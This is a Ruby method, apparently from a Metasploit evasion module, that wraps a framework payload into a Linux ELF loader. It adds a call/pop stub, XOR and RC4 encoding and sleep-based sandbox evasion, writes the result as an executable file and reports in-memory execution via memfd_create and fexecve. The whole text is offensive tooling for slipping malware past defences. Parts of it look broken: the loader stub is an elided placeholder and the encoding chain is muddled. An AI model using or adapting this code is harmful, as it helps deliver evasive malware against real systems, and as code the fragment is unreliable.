def run
  begin
    raw_payload = payload.encoded
    if raw_payload.blank?
      fail_with(Failure::BadConfig, 'Failed to generate payload')
    end

    # Generate dynamic XOR key if not set
    xor_key = datastore['XOR_KEY']
    xor_key = rand(1..255) if xor_key == 0
    
    # Generate filename dynamically
    filename = datastore['FILENAME']
    filename ||= "proc_#{rand(10000..99999)}"
    filename += '.elf' unless filename.end_with?('.elf')

    print_status('Generating payload...')
    
    # Convert payload to ELF
    elf_payload = Msf::Util::EXE.to_linux_x86_elf(framework, raw_payload)
    
    # Create loader that uses call/pop to get ELF address
    loader_stub = [
      0xe8, # call
      0x00, 0x00, 0x00, 0x00, # placeholder for offset
      0xc3, # ret
      # ... rest of the loader ...
    ].pack('C*')
    
    # Calculate offset between call and ELF payload
    offset = elf_payload.length
    loader_stub[1,4] = [offset].pack('V')
    
    # Combine stub and ELF payload
    loader_code = loader_stub + elf_payload
    
    # Apply XOR encoding
    encoded_data = apply_xor(loader_code, xor_key)
    
    # Apply RC4 encryption
    encrypted = rc4_decrypter(data: encoded_data)
    
    # XOR the RC4 result (to reverse XOR during decryption)
    xor_encrypted = apply_xor(encrypted, xor_key)
    
    # Apply sleep evasion FIRST
    sleep_code = sleep_evasion(seconds: datastore['SLEEP_TIME'])
    
    # Combine all components
    complete_loader = sleep_code + xor_encrypted
    
    # Generate final ELF
    final_elf = Msf::Util::EXE.to_linux_x86_elf(framework, complete_loader)

    # Save to file
    File.binwrite(filename, final_elf)
    File.chmod(0o755, filename)
    
    # Success output
    print_good("Payload saved to: #{filename}")
    print_status("XOR Key: 0x#{xor_key.to_s(16).upcase}")
    print_status('Encryption: XOR + RC4')
    print_status('Execution: memfd_create + fexecve')
    
  rescue => e
    print_error("Error: #{e.message}")
    fail_with(Failure::Unknown, 'Module execution failed')
  end
end
